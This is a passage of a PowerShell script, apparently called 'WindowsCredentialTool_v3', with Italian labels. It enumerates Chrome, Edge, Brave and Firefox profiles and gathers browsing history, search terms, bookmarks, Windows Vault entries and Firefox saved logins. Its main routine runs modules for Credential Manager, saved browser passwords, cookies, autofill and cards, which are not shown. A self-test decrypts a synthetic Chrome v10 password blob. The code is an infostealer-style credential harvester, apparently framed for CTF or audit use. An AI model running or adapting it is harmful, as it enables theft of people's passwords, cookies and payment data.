  $browsers=@(
    @{N='Chrome';R="$env:LOCALAPPDATA\Google\Chrome\User Data"},
    @{N='Edge';R="$env:LOCALAPPDATA\Microsoft\Edge\User Data"},
    @{N='Brave';R="$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data"}
  )
  foreach($b in $browsers){
    if(-not (Test-Path $b.R)){ continue }
    $profiles=Get-ChildItem $b.R -Directory -ErrorAction SilentlyContinue | Where-Object { $_.Name -eq 'Default' -or $_.Name -match '^Profile \d+$' }
    foreach($p in $profiles){
      $db=Join-Path $p.FullName 'History'
      if(-not (Test-Path $db)){ continue }
      $tmp=Join-Path $env:TEMP ('wct3_'+[guid]::NewGuid().ToString('N')+'.db')
      if(-not (Copy-DbShared $db $tmp)){ continue }; Add-TempFile $tmp
      try {
        $r1=Get-SqliteData -Path $tmp -FindTable -TableName 'urls'
        if($r1 -gt 0){
          $rows=Get-SqliteData -Path $tmp -RootPage $r1
          $n=0
          foreach($v in $rows){
            if($v.Length -lt 3){ continue }
            $u=if($v[1]){[string]$v[1]}else{''}; $ti=if($v[2]){[string]$v[2]}else{''}
            if($u -and $ti){ $n++ }
          }
          Add-ModuleStat ('History::'+$b.N+':'+$p.Name) "url=$n"
        }
        $r2=Get-SqliteData -Path $tmp -FindTable -TableName 'keyword_search_terms'
        if($r2 -gt 0){
          $rows=Get-SqliteData -Path $tmp -RootPage $r2; $n=0
          foreach($v in $rows){
            if($v.Length -lt 3){ continue }
            $term=if($v[2]){[string]$v[2]}else{''}
            if($term){ $n++ }
          }
          Add-ModuleStat ('Search::'+$b.N+':'+$p.Name) "query=$n"
        }
      } catch { }
      Remove-Item $tmp -Force -ErrorAction SilentlyContinue
    }
  }
}

# ---------------------------------------------------------------- modulo: Bookmarks
function Show-Bookmarks {
  $browsers=@(
    @{N='Chrome';R="$env:LOCALAPPDATA\Google\Chrome\User Data"},
    @{N='Edge';R="$env:LOCALAPPDATA\Microsoft\Edge\User Data"},
    @{N='Brave';R="$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data"}
  )
  foreach($b in $browsers){
    if(-not (Test-Path $b.R)){ continue }
    $profiles=Get-ChildItem $b.R -Directory -ErrorAction SilentlyContinue | Where-Object { $_.Name -eq 'Default' -or $_.Name -match '^Profile \d+$' }
    foreach($p in $profiles){
      $bm=Join-Path $p.FullName 'Bookmarks'
      if(-not (Test-Path $bm)){ continue }
      try {
        $j=Get-Content $bm -Raw | ConvertFrom-Json
        $n=0
        foreach($root in $j.roots.PSObject.Properties){
          if($root.Value -is [pscustomobject] -and $root.Value.children){
            foreach($c in $root.Value.children){
              if($c.type -eq 'url' -and $c.url){ $n++ }
            }
          }
        }
        Add-ModuleStat ('Bookmarks::'+$b.N+':'+$p.Name) "voci=$n"
      } catch { }
    }
  }
}

# ---------------------------------------------------------------- modulo: Vault
function Show-Vault {
  try {
    $vaults=[BagleyV2]::ReadVault()
    if(-not $vaults -or $vaults.Count -eq 0){ Add-ModuleStat 'Vault::' 'API disponibili ma nessun vault enumerato'; return }
    foreach($v in $vaults){
      $note=if($v.Note){'; '+$v.Note}else{''}
      if($v.Items -gt 0){
        Show-Row 'RILEVAMENTO' 'Vault' $v.Id '' ('elementi esposti: '+$v.Items) $note
      } else {
        Add-ModuleStat ("Vault::"+$v.Id) ('0 elementi esposti dalle API'+$note)
      }
    }
  } catch { Add-ModuleStat 'Vault::' ('API non disponibili: '+$_.Exception.Message) }
}

# ---------------------------------------------------------------- modulo: Firefox
function Show-Firefox {
  $profs=Get-ChildItem "$env:APPDATA\Mozilla\Firefox\Profiles" -Directory -ErrorAction SilentlyContinue
  if(-not $profs -or $profs.Count -eq 0){ Add-ModuleStat 'Firefox::' 'assente (nessun profilo)'; return }
  foreach($p in $profs){
    $lj=Join-Path $p.FullName 'logins.json'
    if(-not (Test-Path $lj)){ Add-ModuleStat ('Firefox::'+$p.Name) 'profilo senza logins.json'; continue }
    try {
      $j=Get-Content $lj -Raw | ConvertFrom-Json
      if(-not $j.logins -or $j.logins.Count -eq 0){ Add-ModuleStat ('Firefox::'+$p.Name) 'logins.json senza voci'; continue }
      foreach($l in $j.logins){
        Show-Row 'RILEVAMENTO' ('Firefox:'+$p.Name) $l.hostname $l.encryptedUsername '<NSS cifrato>' 'decifratura NSS non eseguita: nessuna libreria aggiunta al sistema'
      }
    } catch { Show-Row 'ERRORE' ('Firefox:'+$p.Name) $lj '' '' ('parse logins.json: '+$_.Exception.Message) }
  }
}

# ---------------------------------------------------------------- selftest (dati sintetici)
function Invoke-SelfTest {
  Write-Output '=== SELF-TEST (dati sintetici, nessuna credenziale reale) ==='
  $allOk=$true
  try {
    $key=New-Object byte[] 32; for($i=0;$i -lt 32;$i++){ $key[$i]=[byte]($i) }
    $nonce=New-Object byte[] 12; for($i=0;$i -lt 12;$i++){ $nonce[$i]=[byte](10+$i) }
    $plain='CTF-SYNTHETIC-'+[guid]::NewGuid().ToString('N')
    # replica dei blob reali di Chrome >=130: plaintext = 32 byte hash (non stampabili) + password
    $prefix=New-Object byte[] 32; for($i=0;$i -lt 32;$i++){ $prefix[$i]=[byte](($i*7) % 32) }
    $raw=New-Object byte[] (32+[Text.Encoding]::UTF8.GetByteCount($plain))
    [Array]::Copy($prefix,0,$raw,0,32)
    [Array]::Copy([Text.Encoding]::UTF8.GetBytes($plain),0,$raw,32,$raw.Length-32)
    $tag=$null; $err=$null
    $ctR=[BagleyV2]::GcmEncrypt($key,$nonce,[Text.Encoding]::UTF8.GetBytes($plain),[ref]$tag,[ref]$err)
    if($null -eq $ctR){ Write-Output ("  [FAIL] GCM encrypt: $err"); $script:ExitCode=1; return }
    $err=$null
    $back=[BagleyV2]::GcmDecrypt($key,$nonce,$ctR,$tag,[ref]$err)
    $ok1=($null -ne $back) -and ([Text.Encoding]::UTF8.GetString($back) -eq $plain)
    Write-Output ("  GCM round-trip    : " + $(if($ok1){'PASS'}else{'FAIL'}))
    if(-not $ok1){ $allOk=$false }
    $tag2=$null; $err=$null
    $ct=[BagleyV2]::GcmEncrypt($key,$nonce,$raw,[ref]$tag2,[ref]$err)
    if($null -eq $ct){ Write-Output ("  [FAIL] GCM encrypt(v10): $err"); $script:ExitCode=1; return }
    $tag=$tag2
    $blob=New-Object byte[] (3+12+$ct.Length+16)
    $blob[0]=[byte]0x76;$blob[1]=[byte]0x31;$blob[2]=[byte]0x30
    [Array]::Copy($nonce,0,$blob,3,12); [Array]::Copy($ct,0,$blob,15,$ct.Length); [Array]::Copy($tag,0,$blob,15+$ct.Length,16)
    $dec=Decode-ChromeBlob $blob $key
    $ok2=($dec[0] -eq 'RECUPERATA' -and $dec[1] -eq $plain)
    Write-Output ("  blob v10 sintetico: " + $(if($ok2){'PASS'}else{'FAIL'})+" (stato: $($dec[0]))")
    if(-not $ok2){ $allOk=$false }
    $v20=New-Object byte[] 45; $v20[0]=[byte]0x76;$v20[1]=[byte]0x32;$v20[2]=[byte]0x30
    $dec2=Decode-ChromeBlob $v20 $key
    $ok3=($dec2[0] -eq 'CRITTOGRAFATA')
    Write-Output ("  blob v20 sintetico: " + $(if($ok3){'PASS (classificato, non decifrato)'}else{'FAIL'})+" (stato: $($dec2[0]))")
    if(-not $ok3){ $allOk=$false }
  } catch { Write-Output ("  [FAIL] eccezione: "+$_.Exception.Message); $allOk=$false }
  if($allOk){ Write-Output 'SELF-TEST: TUTTI I TEST SUPERATI'; $script:ExitCode=0 } else { Write-Output 'SELF-TEST: FALLITO'; $script:ExitCode=1 }
}

# ---------------------------------------------------------------- main
$script:ExitCode=0
try {
  if($SelfTest){
    Invoke-SelfTest
    Remove-TempFiles
    exit [int]$script:ExitCode
  }
  if(-not $NoBanner){
    $ed=$PSVersionTable.PSEdition
    $compat='PS '+$PSVersionTable.PSVersion+' ('+$ed+')'
    if($ed -eq 'Desktop'){ $compat+=' | compatibilita PS7: nessuna sintassi PS7-only, ma PS7 non installato su questo host (non dichiarato verificato)' }
    Write-Output ("=== WindowsCredentialTool_v3 | {0} | {1} ===" -f $compat,(Get-Date -Format 'yyyy-MM-dd HH:mm:ss'))
  }
  Add-Type -AssemblyName System.Security
  Show-CredManager
  Show-Chromium
  Show-Cookies
  Show-WebData
  Show-History
  Show-Bookmarks
  Show-Vault
  Show-Firefox
} catch {
  Write-Output ("  [ERRORE GLOBALE] {0}" -f $_.Exception.Message)
  $script:ExitCode=1
} finally {
  Remove-TempFiles
}
if(-not $SelfTest){
  Write-Output ''
  Write-Output '=== RIEPILOGO ==='
  $cats=@('RECUPERATA','COOKIE','AUTOFILL','CARD','CRITTOGRAFATA','VUOTA','RILEVAMENTO','ERRORE')
  $parts=@()
  foreach($cat in $cats){ $n=($script:Summary | Where-Object { $_.Cat -eq $cat }).Count; if($n -gt 0){ $parts+=("$cat=$n") } }
  Write-Output ("  " + ($parts -join '  '))
  Write-Output '  --- moduli ---'
  foreach($m in $script:Summary | Where-Object { $_.Cat -eq 'MODULO' }){ Write-Output ("  :: {0}" -f $m.Src) }
  $left=(Get-ChildItem (Join-Path $env:TEMP 'wct3_*.db') -ErrorAction SilentlyContinue).Count
  if($left -gt 0){ Write-Output ("  [AVVISO] copie temporanee residue: $left") }
}
exit $script:ExitCode